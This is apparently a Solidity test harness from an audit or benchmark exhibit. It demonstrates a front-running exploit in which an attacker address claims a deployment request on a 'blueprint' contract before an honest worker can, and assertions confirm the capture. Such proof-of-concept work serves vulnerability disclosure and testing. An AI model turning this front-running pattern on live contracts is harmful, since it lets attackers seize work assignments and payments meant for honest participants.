// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L01_r1 is ExhibitHarness {
    address internal constant HONEST_WORKER = address(0xB0B);
    address internal constant ATTACKER = address(0xBAD);
    address internal constant USER = address(0xCAFE);
    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER_URL = "https://example.com";

    function _createRequest(bytes32 pid) private returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createAgentWithToken(pid, PROPOSAL, address(0), SERVER_URL, address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req1 = _createRequest(pid1);
        bytes32 req2 = _createRequest(pid2);

        bytes memory claim1 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1);
        vm.prank(HONEST_WORKER);
        bool okBefore = _probe("submitDeploymentRequest", address(blueprint), claim1);
        assertTrue(okBefore, "honest claim before attack failed");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        bytes memory claim2 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2);
        vm.prank(HONEST_WORKER);
        bool okAfter = _probe("submitDeploymentRequest", address(blueprint), claim2);
        assertFalse(okAfter, "honest worker still able to claim after front-run");

        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorkerAddr, ATTACKER, "attacker did not capture request");
    }
}
